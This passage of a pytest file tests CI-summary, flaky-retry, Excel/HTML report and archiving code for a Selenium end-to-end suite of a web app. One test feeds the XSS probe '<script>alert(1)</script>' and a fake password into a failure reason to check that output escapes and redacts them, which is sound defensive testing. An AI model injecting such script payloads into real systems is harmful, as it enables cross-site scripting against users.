        no_auth_rep = build_canonical_report(
            executed_results=[all_res[c] for c in no_auth_ids],
            inventory=inv,
            scheduled_ids=no_auth_ids,
            collected_count=11,
            generated_at_utc="2026-12-11T12:00:00Z",
        )
        # Include an overlapping duplicate case_id intentionally to prove deduplication
        auth_rep = build_canonical_report(
            executed_results=[all_res[c] for c in auth_ids],
            inventory=inv,
            scheduled_ids=auth_ids,
            collected_count=124,
            generated_at_utc="2026-12-11T12:01:00Z",
        )
        auth_rep["results"].append(no_auth_rep["results"][0])

        md = build_combined_ci_summary(
            no_auth_report=no_auth_rep,
            auth_report=auth_rep,
            deployment_url="https://harshav-info.github.io/Bio-analyzer-app/",
            build_status="success",
            deploy_status="success",
            no_auth_job_status="success",
            auth_job_status="success",
            run_url="https://github.com/Harshav-info/Bio-analyzer-app/actions/runs/999",
            generated_at_utc="2026-12-11T12:02:00Z",
        )
        assert "| Total Live Test Cases | 135 |" in md
        assert "| Executed | 135 |" in md
        assert "| Passed (Clean) | 135 |" in md
        assert "| Flaky (Recovered on Retry) | 0 |" in md
        assert "| Full Coverage (`PASS`) | 132 |" in md
        assert "| Partial Coverage (`PARTIAL`) | 3 |" in md
        assert "| Pass Percentage (of 135 total live cases) | 100.0% |" in md
        assert "COMPLETE (135/135 live cases accounted)" in md
        assert "30-day retention" in md

    def test_21_combined_ci_summary_handles_missing_suite_and_escapes_markdown_and_secrets(self):
        from e2e.reporting.ci_summary import build_combined_ci_summary

        inv = load_approved_live_selenium_inventory()
        no_auth_ids = sorted(
            cid for cid, e in inv.items() if str(e.get("requires_qa_account_or_data", "")).lower() == "none"
        )
        all_res = {r.case_id: r for r in _make_full_38_results(inv)}
        secret = "SecretPW!882"
        all_res[no_auth_ids[0]].execution_outcome = "failed_app"
        all_res[no_auth_ids[0]].display_status = "FAILED_APP"
        all_res[no_auth_ids[0]].failure_reason = f"Pipe | <script>alert(1)</script> {secret}"

        no_auth_rep = build_canonical_report(
            executed_results=[all_res[c] for c in no_auth_ids],
            inventory=inv,
            scheduled_ids=no_auth_ids,
            collected_count=6,
            secrets=(secret,),
            generated_at_utc="2026-12-11T12:00:00Z",
        )
        md = build_combined_ci_summary(
            no_auth_report=no_auth_rep,
            auth_report=None,
            deployment_url="https://harshav-info.github.io/Bio-analyzer-app/",
            build_status="success",
            deploy_status="success",
            no_auth_job_status="failure",
            auth_job_status="skipped",
            secrets=(secret,),
            generated_at_utc="2026-12-11T12:02:00Z",
        )
        assert "INCOMPLETE (missing suite report)" in md
        assert "| Pass Percentage (of 135 total live cases) | 100.0% |" not in md
        assert "| Failed (`failed_app` + `failed_infra`) | 1 (1 app / 0 infra) |" in md
        assert secret not in md
        assert "<script>" not in md
        assert r"\<script\>" in md
        assert "`bioanalyzer-e2e-reports-authenticated`: **Not available**" in md

    def test_22_combined_ci_summary_cli_writes_output_file_cleanly(self, tmp_path: Path):
        from e2e.reporting.ci_summary import main as ci_summary_main

        inv = load_approved_live_selenium_inventory()
        no_auth_ids = sorted(
            cid for cid, e in inv.items() if str(e.get("requires_qa_account_or_data", "")).lower() == "none"
        )
        all_res = {r.case_id: r for r in _make_full_38_results(inv)}
        rep = build_canonical_report(
            executed_results=[all_res[c] for c in no_auth_ids],
            inventory=inv,
            scheduled_ids=no_auth_ids,
            collected_count=6,
            generated_at_utc="2026-12-11T12:00:00Z",
        )
        no_auth_json = tmp_path / "no_auth_results.json"
        no_auth_json.write_text(json.dumps(rep), encoding="utf-8")
        out_md = tmp_path / "step_summary.md"

        rc = ci_summary_main(
            [
                "--no-auth-json",
                str(no_auth_json),
                "--auth-json",
                str(tmp_path / "missing_auth.json"),
                "--deployment-url",
                "https://harshav-info.github.io/Bio-analyzer-app/",
                "--build-status",
                "success",
                "--deploy-status",
                "success",
                "--no-auth-status",
                "success",
                "--auth-status",
                "success",
                "--output",
                str(out_md),
            ]
        )
        assert rc == 0
        written = out_md.read_text(encoding="utf-8")
        assert "## BioAnalyzer — Live Selenium E2E Combined Summary" in written
        assert "| Executed | 11 |" in written


@pytest.mark.framework
class TestPhase7F3RetryAndFlakyReporting:
    """Offline + subprocess tests for controlled Selenium retries and flaky tracking."""

    def test_23_collector_rerun_then_pass_classified_as_flaky_with_initial_failure_preserved(self, tmp_path: Path):
        inv = load_approved_live_selenium_inventory()
        cid = "BA-AUTH-001"
        nodeid = "e2e/tests/test_auth.py::test_ba_auth_001"
        collector = BioAnalyzerReportCollector(
            reports_dir=tmp_path,
            inventory={cid: inv[cid]},
            target_host="harshav-info.github.io",
            retries_enabled=True,
        )
        collector.scheduled_ids = [cid]
        collector.collected_count = 1
        collector.case_id_by_nodeid[nodeid] = cid
        collector.test_name_by_nodeid[nodeid] = "test_ba_auth_001"

        class _FakeRep:
            def __init__(self, when, outcome, duration=0.2, longreprtext=""):
                self.nodeid = nodeid
                self.when = when
                self.outcome = outcome
                self.failed = outcome == "failed"
                self.passed = outcome == "passed"
                self.skipped = outcome == "skipped"
                self.duration = duration
                self.longreprtext = longreprtext
                self.longrepr = longreprtext
                self.user_properties = ()

        # Attempt 1: setup passes, call fails -> pytest-rerunfailures emits outcome="rerun"
        collector.ingest_logreport(_FakeRep("setup", "passed", 0.1))
        collector.ingest_logreport(_FakeRep("call", "rerun", 0.4, "AssertionError: transient banner delay"))
        collector.ingest_logreport(_FakeRep("teardown", "passed", 0.1))
        # Attempt 2: setup passes, call passes, teardown passes
        collector.ingest_logreport(_FakeRep("setup", "passed", 0.1))
        collector.ingest_logreport(_FakeRep("call", "passed", 0.3))
        collector.ingest_logreport(_FakeRep("teardown", "passed", 0.1))

        report = collector.finalize_report_data()
        r = report["results"][0]
        assert r["execution_outcome"] == "flaky"
        assert r["display_status"] == "FLAKY"
        assert r["attempts"] == 2
        assert r["initial_outcome"] == "failed_app"
        assert "transient banner delay" in (r["initial_failure_reason"] or "")
        assert "transient banner delay" in (r["failure_reason"] or "")
        assert report["summary"]["passed"] == 0
        assert report["summary"]["flaky"] == 1
        assert report["summary"]["retries_enabled"] is True
        assert report["summary"]["flaky_measurement_status"] == "MEASURED"
        assert report["summary"]["flaky_rate_pct"] == 100.0

    def test_24_collector_persistent_failure_infra_recovery_and_skipped_no_retry(self, tmp_path: Path):
        inv = load_approved_live_selenium_inventory()
        c_persist, c_infra_flaky, c_skip = "BA-AUTH-001", "BA-AUTH-004", "BA-AUTH-005"
        sub_inv = {c: inv[c] for c in (c_persist, c_infra_flaky, c_skip)}
        collector = BioAnalyzerReportCollector(
            reports_dir=tmp_path,
            inventory=sub_inv,
            target_host="harshav-info.github.io",
            retries_enabled=True,
        )
        collector.scheduled_ids = [c_persist, c_infra_flaky, c_skip]
        collector.collected_count = 3
        for c in collector.scheduled_ids:
            nid = f"e2e/tests/t.py::{c}"
            collector.case_id_by_nodeid[nid] = c
            collector.test_name_by_nodeid[nid] = c

        class _FakeRep:
            def __init__(self, nid, when, outcome, longreprtext=""):
                self.nodeid = nid
                self.when = when
                self.outcome = outcome
                self.failed = outcome == "failed"
                self.passed = outcome == "passed"
                self.skipped = outcome == "skipped"
                self.duration = 0.2
                self.longreprtext = longreprtext
                self.longrepr = longreprtext
                self.user_properties = ()

        # 1. Persistent failure across 2 attempts preserves BOTH initial and final failure reasons
        nid1 = f"e2e/tests/t.py::{c_persist}"
        collector.ingest_logreport(_FakeRep(nid1, "setup", "passed"))
        collector.ingest_logreport(_FakeRep(nid1, "call", "rerun", "AssertionError: first attempt boom"))
        collector.ingest_logreport(_FakeRep(nid1, "teardown", "passed"))
        collector.ingest_logreport(_FakeRep(nid1, "setup", "passed"))
        collector.ingest_logreport(_FakeRep(nid1, "call", "failed", "AssertionError: second attempt boom"))
        collector.ingest_logreport(_FakeRep(nid1, "teardown", "passed"))

        # 2. Infra failure followed by successful retry -> flaky with initial_outcome=failed_infra
        nid2 = f"e2e/tests/t.py::{c_infra_flaky}"
        collector.ingest_logreport(_FakeRep(nid2, "setup", "passed"))
        collector.ingest_logreport(_FakeRep(nid2, "call", "rerun", "WebDriverException: net::ERR_CONNECTION_RESET"))
        collector.ingest_logreport(_FakeRep(nid2, "teardown", "passed"))
        collector.ingest_logreport(_FakeRep(nid2, "setup", "passed"))
        collector.ingest_logreport(_FakeRep(nid2, "call", "passed"))
        collector.ingest_logreport(_FakeRep(nid2, "teardown", "passed"))

        # 3. Skipped test -> attempts=1, not retried
        nid3 = f"e2e/tests/t.py::{c_skip}"
        collector.ingest_logreport(_FakeRep(nid3, "setup", "skipped", "Skipped intentionally"))
        collector.ingest_logreport(_FakeRep(nid3, "teardown", "passed"))

        report = collector.finalize_report_data()
        by_id = {r["case_id"]: r for r in report["results"]}
        assert by_id[c_persist]["execution_outcome"] == "failed_app"
        assert by_id[c_persist]["attempts"] == 2
        assert "first attempt boom" in by_id[c_persist]["initial_failure_reason"]
        assert "second attempt boom" in by_id[c_persist]["failure_reason"]

        assert by_id[c_infra_flaky]["execution_outcome"] == "flaky"
        assert by_id[c_infra_flaky]["attempts"] == 2
        assert by_id[c_infra_flaky]["initial_outcome"] == "failed_infra"
        assert "ERR_CONNECTION_RESET" in by_id[c_infra_flaky]["initial_failure_reason"]

        assert by_id[c_skip]["execution_outcome"] == "skipped"
        assert by_id[c_skip]["attempts"] == 1

    def test_25_retries_enabled_zero_flaky_is_0_pct_measured_and_reports_consistent(self, tmp_path: Path):
        from e2e.reporting.ci_summary import build_combined_ci_summary

        inv = load_approved_live_selenium_inventory()
        results = _make_full_38_results(inv)
        # First check: retries_enabled=True, 0 flaky -> 0.0% MEASURED
        clean_rep = build_canonical_report(
            executed_results=results,
            inventory=inv,
            scheduled_ids=inv.keys(),
            collected_count=38,
            retries_enabled=True,
            generated_at_utc="2026-12-11T12:00:00Z",
        )
        assert clean_rep["summary"]["flaky_measurement_status"] == "MEASURED"
        assert clean_rep["summary"]["flaky_rate_pct"] == 0.0
        assert clean_rep["summary"]["flaky_gate_status"] == "PASS"

        # Second check: 1 flaky case -> separately tracked across HTML, Excel, and CI summary
        results_flaky = _make_full_38_results(inv)
        results_flaky[0].execution_outcome = "flaky"
        results_flaky[0].display_status = "FLAKY"
        results_flaky[0].attempts = 2
        results_flaky[0].initial_outcome = "failed_app"
        results_flaky[0].initial_failure_reason = "AssertionError: transient flicker"
        results_flaky[0].failure_reason = "AssertionError: transient flicker"

        flaky_rep = build_canonical_report(
            executed_results=results_flaky,
            inventory=inv,
            scheduled_ids=inv.keys(),
            collected_count=38,
            retries_enabled=True,
            generated_at_utc="2026-12-11T12:00:00Z",
        )
        paths = generate_all_reports(flaky_rep, tmp_path)
        html_txt = paths["html"].read_text(encoding="utf-8")
        assert "transient flicker" in html_txt
        assert "FLAKY" in html_txt

        wb_auto = load_workbook(paths["automation_report_xlsx"])
        assert wb_auto["Passed Tests"].max_row == 135  # 134 clean passes + header (flaky excluded!)
        assert wb_auto["Defect Summary"].max_row == 2  # 1 flaky triage entry + header
        wb_pass = load_workbook(paths["passed_xlsx"])
        assert wb_pass["Passed Tests"].max_row == 135

        wb_sum = load_workbook(paths["summary_xlsx"])
        sum_map = {r[0].value: r[1].value for r in wb_sum["Execution Summary"].iter_rows(min_row=2)}
        assert sum_map["Flaky (Recovered on Retry)"] == 1
        assert sum_map["Flaky Measurement Status"] == "MEASURED"

        ci_md = build_combined_ci_summary(
            no_auth_report=flaky_rep,
            auth_report=flaky_rep,
            deployment_url="https://harshav-info.github.io/Bio-analyzer-app/",
            build_status="success",
            deploy_status="success",
            no_auth_job_status="success",
            auth_job_status="success",
        )
        assert "| Passed (Clean) | 134 |" in ci_md
        assert "| Flaky (Recovered on Retry) | 1 |" in ci_md
        assert "`0.74%` (`MEASURED`; 1 flaky)" in ci_md
        assert "### Flaky Recoveries (Passed on Retry)" in ci_md
        assert "transient flicker" in ci_md

    def test_26_backward_compatibility_with_legacy_json_without_retry_fields(self, tmp_path: Path):
        from e2e.reporting.ci_summary import build_combined_ci_summary

        inv = load_approved_live_selenium_inventory()
        legacy = build_canonical_report(
            executed_results=_make_full_38_results(inv),
            inventory=inv,
            scheduled_ids=inv.keys(),
            collected_count=38,
            retries_enabled=False,
            generated_at_utc="2026-12-11T12:00:00Z",
        )
        # Strip new retry fields to simulate pre-7F.3 results.json
        for r in legacy["results"]:
            r.pop("attempts", None)
            r.pop("initial_outcome", None)
            r.pop("initial_failure_reason", None)
        legacy["summary"].pop("retries_enabled", None)

        paths = generate_all_reports(legacy, tmp_path)
        wb_auto = load_workbook(paths["automation_report_xlsx"])
        assert wb_auto["Executed Test Cases"].max_row == 136
        md = build_combined_ci_summary(
            no_auth_report=legacy,
            auth_report=legacy,
            deployment_url="https://harshav-info.github.io/Bio-analyzer-app/",
            build_status="success",
            deploy_status="success",
        )
        assert "| Flaky Rate | `NOT_MEASURED` *(retries disabled)* |" in md

    def test_27_real_subprocess_pytest_rerunfailures_records_flaky_and_persistent_failure(self, tmp_path: Path):
        import subprocess
        import sys

        state_file = tmp_path / "attempt_counter.txt"
        test_file = tmp_path / "test_sub_rerun.py"
        report_dir = tmp_path / "sub_reports"
        test_file.write_text(
            f"""
from pathlib import Path
import pytest

STATE = Path({str(state_file)!r})

@pytest.mark.case_id("BA-AUTH-001")
def test_flaky_recovers_on_second_attempt():
    count = int(STATE.read_text()) if STATE.exists() else 0
    count += 1
    STATE.write_text(str(count))
    if count == 1:
        raise AssertionError("Simulated transient first-attempt error")

@pytest.mark.case_id("BA-AUTH-004")
def test_persistent_failure_both_attempts():
    raise AssertionError("Simulated persistent error")

@pytest.mark.case_id("BA-AUTH-005")
def test_skipped_never_retried():
    pytest.skip("Not applicable")
""",
            encoding="utf-8",
        )
        conftest_file = tmp_path / "conftest.py"
        conftest_file.write_text(
            """
from e2e.reporting.plugin import (
    pytest_addoption,
    pytest_collection_modifyitems,
    pytest_configure,
    pytest_deselected,
    pytest_runtest_logreport,
    pytest_sessionfinish,
    pytest_sessionstart,
)
""",
            encoding="utf-8",
        )
        repo_root = Path(__file__).resolve().parents[2]
        env = dict(os.environ)
        env["PYTHONPATH"] = str(repo_root)
        proc = subprocess.run(
            [
                sys.executable,
                "-m",
                "pytest",
                str(test_file),
                "-o",
                "markers=case_id",
                "--reruns",
                "1",
                "--reruns-delay",
                "0",
                "--bioanalyzer-report",
                "--bioanalyzer-report-dir",
                str(report_dir),
            ],
            cwd=str(repo_root),
            env=env,
            capture_output=True,
            text=True,
            timeout=60,
        )
        # Persistent failure causes pytest exit code 1 while report is still generated
        assert proc.returncode == 1, proc.stdout + proc.stderr
        data = json.loads((report_dir / "results.json").read_text(encoding="utf-8"))
        by_id = {r["case_id"]: r for r in data["results"]}

        assert data["summary"]["retries_enabled"] is True
        assert data["summary"]["flaky_measurement_status"] == "MEASURED"
        assert int(state_file.read_text(encoding="utf-8")) == 2
        assert data["summary"]["passed"] == 0
        assert data["summary"]["flaky"] == 1
        assert by_id["BA-AUTH-001"]["execution_outcome"] == "flaky"
        assert by_id["BA-AUTH-001"]["attempts"] == 2
        assert "Simulated transient first-attempt error" in (by_id["BA-AUTH-001"]["initial_failure_reason"] or "")

        assert by_id["BA-AUTH-004"]["execution_outcome"] == "failed_app"
        assert by_id["BA-AUTH-004"]["attempts"] == 2
        assert "Simulated persistent error" in (by_id["BA-AUTH-004"]["initial_failure_reason"] or "")
        assert "Simulated persistent error" in (by_id["BA-AUTH-004"]["failure_reason"] or "")

        assert by_id["BA-AUTH-005"]["execution_outcome"] == "skipped"
        assert by_id["BA-AUTH-005"]["attempts"] == 1
        assert (report_dir / "Automation_Test_Report.xlsx").is_file()
        wb_passed = load_workbook(report_dir / "Passed_Test_Cases.xlsx")
        assert wb_passed["Passed Tests"].max_row == 1  # Header only; flaky case excluded from clean passes

    def test_28_h1_call_and_teardown_failure_same_attempt_counts_two_attempts(self, tmp_path: Path):
        inv = load_approved_live_selenium_inventory()
        cid = "BA-AUTH-001"
        nodeid = "e2e/tests/test_auth.py::test_h1_probe"

        class _FakeRep:
            def __init__(self, when, outcome, rerun=None, text=""):
                self.nodeid = nodeid
                self.when = when
                self.outcome = outcome
                if rerun is not None:
                    self.rerun = rerun
                self.failed = outcome == "failed"
                self.passed = outcome == "passed"
                self.skipped = outcome == "skipped"
                self.duration = 0.1
                self.longreprtext = text
                self.longrepr = text
                self.user_properties = ()

        # Verify BOTH with report.rerun (pytest-rerunfailures==16.7) and without report.rerun
        for use_rerun_attr in (True, False):
            collector = BioAnalyzerReportCollector(
                reports_dir=tmp_path,
                inventory={cid: inv[cid]},
                target_host="harshav-info.github.io",
                retries_enabled=True,
            )
            collector.scheduled_ids = [cid]
            collector.collected_count = 1
            collector.case_id_by_nodeid[nodeid] = cid
            collector.test_name_by_nodeid[nodeid] = "test_h1_probe"

            r0 = 0 if use_rerun_attr else None
            r1 = 1 if use_rerun_attr else None
            collector.ingest_logreport(_FakeRep("setup", "passed", rerun=r0))
            collector.ingest_logreport(_FakeRep("call", "rerun", rerun=r0, text="WebDriverException: tab crashed"))
            collector.ingest_logreport(_FakeRep("teardown", "rerun", rerun=r0, text="WebDriverException: quit failed"))
            collector.ingest_logreport(_FakeRep("setup", "passed", rerun=r1))
            collector.ingest_logreport(_FakeRep("call", "passed", rerun=r1))
            collector.ingest_logreport(_FakeRep("teardown", "passed", rerun=r1))

            rep = collector.finalize_report_data()
            r = rep["results"][0]
            assert r["attempts"] == 2
            assert r["execution_outcome"] == "flaky"
            assert r["initial_outcome"] == "failed_infra"
            assert r["initial_outcome"] != "passed"
            assert "tab crashed" in (r["initial_failure_reason"] or "")

    def test_29_m1_passing_call_then_teardown_failure_with_and_without_retry(self, tmp_path: Path):
        inv = load_approved_live_selenium_inventory()
        cid = "BA-AUTH-001"
        nodeid = "e2e/tests/test_auth.py::test_m1_probe"

        class _FakeRep:
            def __init__(self, when, outcome, rerun=0, text=""):
                self.nodeid = nodeid
                self.when = when
                self.outcome = outcome
                self.rerun = rerun
                self.failed = outcome == "failed"
                self.passed = outcome == "passed"
                self.skipped = outcome == "skipped"
                self.duration = 0.1
                self.longreprtext = text
                self.longrepr = text
                self.user_properties = ()

        # Case B: Passing call + teardown failure triggers retry -> attempt 2 passes
        c_retry = BioAnalyzerReportCollector(
            reports_dir=tmp_path,
            inventory={cid: inv[cid]},
            target_host="harshav-info.github.io",
            retries_enabled=True,
        )
        c_retry.scheduled_ids = [cid]
        c_retry.collected_count = 1
        c_retry.case_id_by_nodeid[nodeid] = cid
        c_retry.test_name_by_nodeid[nodeid] = "test_m1_probe"
        c_retry.ingest_logreport(_FakeRep("setup", "passed", rerun=0))
        c_retry.ingest_logreport(_FakeRep("call", "passed", rerun=0))
        c_retry.ingest_logreport(_FakeRep("teardown", "rerun", rerun=0, text="WebDriverException: teardown quit error"))
        c_retry.ingest_logreport(_FakeRep("setup", "passed", rerun=1))
        c_retry.ingest_logreport(_FakeRep("call", "passed", rerun=1))
        c_retry.ingest_logreport(_FakeRep("teardown", "passed", rerun=1))
        r_retry = c_retry.finalize_report_data()["results"][0]
        assert r_retry["attempts"] == 2
        assert r_retry["execution_outcome"] == "flaky"
        assert r_retry["initial_outcome"] == "failed_infra"
        assert "teardown quit error" in (r_retry["initial_failure_reason"] or "")

        # Case C: Passing call + teardown failure without retry -> final & initial both failed_infra
        c_noretry = BioAnalyzerReportCollector(
            reports_dir=tmp_path,
            inventory={cid: inv[cid]},
            target_host="harshav-info.github.io",
            retries_enabled=False,
        )
        c_noretry.scheduled_ids = [cid]
        c_noretry.collected_count = 1
        c_noretry.case_id_by_nodeid[nodeid] = cid
        c_noretry.test_name_by_nodeid[nodeid] = "test_m1_probe"
        c_noretry.ingest_logreport(_FakeRep("setup", "passed", rerun=0))
        c_noretry.ingest_logreport(_FakeRep("call", "passed", rerun=0))
        c_noretry.ingest_logreport(_FakeRep("teardown", "failed", rerun=0, text="WebDriverException: teardown crash"))
        r_noretry = c_noretry.finalize_report_data()["results"][0]
        assert r_noretry["attempts"] == 1
        assert r_noretry["execution_outcome"] == "failed_infra"
        assert r_noretry["initial_outcome"] == "failed_infra"
        assert r_noretry["initial_outcome"] != "passed"
        assert "teardown crash" in (r_noretry["initial_failure_reason"] or "")
        assert r_noretry["initial_failure_reason"] == r_noretry["failure_reason"]

    def test_30_minor_audit_fixes_mixed_retry_ci_summary_flaky_fill_and_html_cards(self, tmp_path: Path):
        from e2e.reporting.ci_summary import build_combined_ci_summary

        inv = load_approved_live_selenium_inventory()
        results_flaky = _make_full_38_results(inv)
        results_flaky[0].execution_outcome = "flaky"
        results_flaky[0].display_status = "FLAKY"
        results_flaky[0].attempts = 2
        results_flaky[0].initial_outcome = "failed_app"
        results_flaky[0].initial_failure_reason = "AssertionError: transient"
        results_flaky[0].failure_reason = "AssertionError: transient"

        rep_retries_on = build_canonical_report(
            executed_results=results_flaky[:6],
            inventory=inv,
            scheduled_ids=[r.case_id for r in results_flaky[:6]],
            collected_count=6,
            retries_enabled=True,
            generated_at_utc="2026-12-11T12:00:00Z",
        )
        rep_retries_off = build_canonical_report(
            executed_results=results_flaky[6:],
            inventory=inv,
            scheduled_ids=[r.case_id for r in results_flaky[6:]],
            collected_count=32,
            retries_enabled=False,
            generated_at_utc="2026-12-11T12:00:00Z",
        )
        # L2: Mixed retry config must NOT report MEASURED
        ci_md = build_combined_ci_summary(
            no_auth_report=rep_retries_on,
            auth_report=rep_retries_off,
            deployment_url="https://harshav-info.github.io/Bio-analyzer-app/",
            build_status="success",
            deploy_status="success",
        )
        assert "`MIXED_RETRY_CONFIG`" in ci_md
        assert "`MEASURED`" not in ci_md

        # L3: HTML cards include Flaky (Retry) & Retries Enabled; Excel FLAKY cell has amber fill
        paths = generate_all_reports(rep_retries_on, tmp_path / "on")
        html_txt = paths["html"].read_text(encoding="utf-8")
        assert "Flaky (Retry)" in html_txt
        assert "Retries Enabled" in html_txt
        assert ">Yes<" in html_txt

        wb_rep = load_workbook(paths["xlsx"])
        flaky_cell = wb_rep["Test Results"].cell(row=2, column=7)
        assert flaky_cell.value == "FLAKY"
        assert flaky_cell.fill.start_color.rgb.endswith("FEF3C7")

        wb_auto = load_workbook(paths["automation_report_xlsx"])
        auto_flaky_cell = wb_auto["Executed Test Cases"].cell(row=2, column=4)
        assert auto_flaky_cell.value == "FLAKY"
        assert auto_flaky_cell.fill.start_color.rgb.endswith("FEF3C7")

        # L1: Legacy fallback label is NOT_EVALUATED (not UNEVALUATED)
        rep_legacy = dict(rep_retries_off)
        rep_legacy["summary"] = dict(rep_retries_off["summary"])
        rep_legacy["summary"].pop("flaky_gate_status", None)
        rep_legacy["summary"].pop("retries_enabled", None)
        legacy_paths = generate_all_reports(rep_legacy, tmp_path / "legacy")
        wb_leg = load_workbook(legacy_paths["xlsx"])
        leg_map = {r[0].value: r[1].value for r in wb_leg["Executive Summary"].iter_rows(min_row=2)}
        assert leg_map["Flaky Gate Status"] == "NOT_EVALUATED"


@pytest.mark.framework
class TestPhase7F4HistoricalArchiving:
    """Offline tests for Phase 7F.4 automatic historical report archiving & secret scanning."""

    def _seed_archive_root(self, tmp_path: Path) -> Path:
        repo_root = Path(__file__).resolve().parents[2]
        src_reports = repo_root / "docs" / "selenium-reports"
        dst = tmp_path / "docs" / "selenium-reports"
        dst.mkdir(parents=True, exist_ok=True)
        (dst / "index.json").write_text(
            (src_reports / "index.json").read_text(encoding="utf-8"), encoding="utf-8"
        )
        (dst / "README.md").write_text(
            (src_reports / "README.md").read_text(encoding="utf-8"), encoding="utf-8"
        )
        run4_dir = dst / "history" / "2026-12-11_run-4"
        run4_dir.mkdir(parents=True, exist_ok=True)
        (run4_dir / "summary.md").write_text("# Run 4 preserved\n", encoding="utf-8")
        return dst

    def _generate_suite_artifacts(
        self,
        tmp_path: Path,
        *,
        retries_enabled: bool = True,
        with_flaky: bool = False,
        with_failure: bool = False,
    ) -> tuple[Path, Path]:
        inv = load_approved_live_selenium_inventory()
        no_auth_ids = sorted(
            cid for cid, e in inv.items() if str(e.get("requires_qa_account_or_data", "")).lower() == "none"
        )
        auth_ids = sorted(cid for cid in inv.keys() if cid not in set(no_auth_ids))

        no_auth_results = [
            r for r in _make_full_38_results(inv) if r.case_id in set(no_auth_ids)
        ]
        auth_results = [
            r for r in _make_full_38_results(inv) if r.case_id in set(auth_ids)
        ]
        if with_flaky:
            auth_results[0].execution_outcome = "flaky"
            auth_results[0].display_status = "FLAKY"
            auth_results[0].attempts = 2
            auth_results[0].initial_outcome = "failed_app"
            auth_results[0].initial_failure_reason = "AssertionError: transient retry"
            auth_results[0].failure_reason = "AssertionError: transient retry"
        if with_failure:
            auth_results[1].execution_outcome = "failed_app"
            auth_results[1].display_status = "FAILED_APP"
            auth_results[1].attempts = 2
            auth_results[1].initial_outcome = "failed_app"
            auth_results[1].initial_failure_reason = "AssertionError: persistent err"
            auth_results[1].failure_reason = "AssertionError: persistent err"

        no_auth_rep = build_canonical_report(
            executed_results=no_auth_results,
            inventory=inv,
            scheduled_ids=no_auth_ids,
            collected_count=len(no_auth_ids),
            retries_enabled=retries_enabled,
            generated_at_utc="2026-12-12T08:00:00Z",
        )
        auth_rep = build_canonical_report(
            executed_results=auth_results,
            inventory=inv,
            scheduled_ids=auth_ids,
            collected_count=len(auth_ids),
            retries_enabled=retries_enabled,
            generated_at_utc="2026-12-12T08:01:00Z",
        )
        no_auth_dir = tmp_path / "dl_no_auth"
        auth_dir = tmp_path / "dl_auth"
        generate_all_reports(no_auth_rep, no_auth_dir)
        generate_all_reports(auth_rep, auth_dir)
        # Add screenshots/logs that archiver must EXCLUDE
        (auth_dir / "screenshots").mkdir(parents=True, exist_ok=True)
        (auth_dir / "screenshots" / "fail.png").write_bytes(b"\x89PNG\r\n\x1a\nfake")
        (auth_dir / "logs").mkdir(parents=True, exist_ok=True)
        (auth_dir / "logs" / "console.log").write_text("console dump", encoding="utf-8")
        return no_auth_dir, auth_dir

    def test_31_complete_archive_preserves_run4_updates_latest_and_readme(self, tmp_path: Path):
        from e2e.reporting.archive import archive_selenium_run

        root = self._seed_archive_root(tmp_path)
        prior_keys = [
            r["run_key"]
            for r in json.loads((root / "index.json").read_text(encoding="utf-8"))["runs"]
        ]
        assert "2026-12-11_run-4" in prior_keys
        no_auth_dir, auth_dir = self._generate_suite_artifacts(tmp_path, with_flaky=True)
        res = archive_selenium_run(
            archive_root=root,
            run_number=9,
            run_id="999000111",
            run_attempt=1,
            run_url="https://github.com/Harshav-info/Bio-analyzer-app/actions/runs/999000111",
            commit_sha="1234567890abcdef1234567890abcdef12345678",
            branch="feat/selenium-e2e-framework",
            no_auth_dir=no_auth_dir,
            auth_dir=auth_dir,
            no_auth_job_status="success",
            auth_job_status="success",
            generated_at_utc="2026-12-12T08:05:00Z",
        )
        assert res["status"] == "archived"
        assert res["run_key"] == "2026-12-12_run-9"
        assert res["completeness"] == "COMPLETE"

        run_dir = root / "history" / "2026-12-12_run-9"
        assert (run_dir / "summary.md").is_file()
        assert (run_dir / "metrics.json").is_file()
        assert (run_dir / "authenticated" / "report.html").is_file()
        assert (run_dir / "authenticated" / "Automation_Test_Report.xlsx").is_file()
        assert (run_dir / "authenticated" / "Summary_Report.xlsx").is_file()
        assert (run_dir / "unauthenticated" / "report.html").is_file()
        assert not (run_dir / "authenticated" / "screenshots").exists()
        assert not (run_dir / "authenticated" / "logs").exists()

        metrics = json.loads((run_dir / "metrics.json").read_text(encoding="utf-8"))
        assert metrics["metrics"]["passed"] == 134
        assert metrics["metrics"]["flaky"] == 1
        assert metrics["metrics"]["flaky_measurement_status"] == "MEASURED"

        # Run #4 preserved in index.json + on disk
        idx = json.loads((root / "index.json").read_text(encoding="utf-8"))
        assert idx["latest_run_key"] == "2026-12-12_run-9"
        assert [r["run_key"] for r in idx["runs"]] == ["2026-12-12_run-9"] + prior_keys
        assert (root / "history" / "2026-12-11_run-4" / "summary.md").read_text(encoding="utf-8") == "# Run 4 preserved\n"

        # Latest summary relative links & README history table updated
        latest_md = (root / "latest-summary.md").read_text(encoding="utf-8")
        assert "./history/2026-12-12_run-9/summary.md" in latest_md
        assert "./history/2026-12-12_run-9/authenticated/report.html" in latest_md
        assert "./history/2026-12-12_run-9/unauthenticated/report.html" in latest_md
        readme_md = (root / "README.md").read_text(encoding="utf-8")
        assert "2026-12-12_run-9" in readme_md
        assert "2026-12-11_run-4" in readme_md
        assert "30 days" in readme_md

    def test_32_missing_auth_missing_no_auth_and_no_reports_available(self, tmp_path: Path):
        from e2e.reporting.archive import archive_selenium_run

        root = self._seed_archive_root(tmp_path)
        no_auth_dir, auth_dir = self._generate_suite_artifacts(tmp_path)

        # Missing authenticated artifact
        r1 = archive_selenium_run(
            archive_root=root,
            run_number=10,
            run_id="100001",
            commit_sha="aaaa1111bbbb2222cccc3333dddd4444eeee5555",
            branch="feat/selenium-e2e-framework",
            no_auth_dir=no_auth_dir,
            auth_dir=None,
            no_auth_job_status="success",
            auth_job_status="skipped",
            generated_at_utc="2026-12-12T09:00:00Z",
        )
        assert r1["completeness"] == "INCOMPLETE"
        m1 = json.loads((root / "history" / "2026-12-12_run-10" / "metrics.json").read_text(encoding="utf-8"))
        assert m1["metrics"]["executed"] == 11
        assert m1["suites"]["authenticated"]["present"] is False

        # Missing unauthenticated artifact
        r2 = archive_selenium_run(
            archive_root=root,
            run_number=11,
            run_id="100002",
            commit_sha="aaaa1111bbbb2222cccc3333dddd4444eeee5555",
            branch="feat/selenium-e2e-framework",
            no_auth_dir=None,
            auth_dir=auth_dir,
            no_auth_job_status="failure",
            auth_job_status="success",
            generated_at_utc="2026-12-12T10:00:00Z",
        )
        assert r2["completeness"] == "INCOMPLETE"
        m2 = json.loads((root / "history" / "2026-12-12_run-11" / "metrics.json").read_text(encoding="utf-8"))
